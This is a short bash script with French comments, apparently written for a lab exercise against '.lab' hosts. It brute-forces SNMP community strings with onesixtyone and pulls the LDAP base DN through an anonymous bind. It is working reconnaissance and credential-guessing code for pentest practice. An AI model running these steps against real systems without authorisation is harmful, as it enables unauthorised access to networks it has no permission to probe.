#!/bin/bash
# Foothold non authentifie : community SNMP + base DN LDAP. 2 lignes, rien d'autre.

# 1) Community SNMP : brute via onesixtyone (qui veut une IP -> on resout d'abord).
IP=$(getent hosts monitor.carmichael.lab | awk '{ print $1 }')
onesixtyone -c reference/communities.txt "$IP" 2>/dev/null \
  | grep -oE '\[[^]]+\]' \
  | tr -d '[]' \
  | head -n1

# 2) Base DN LDAP : bind anonyme -> RootDSE -> namingContexts.
ldapsearch -x -H ldap://directory.carmichael.lab -b "" -s base namingContexts 2>/dev/null \
  | awk '/^namingContexts:/ { print $2 }' \
  | sed 's/dc=/DC=/g'
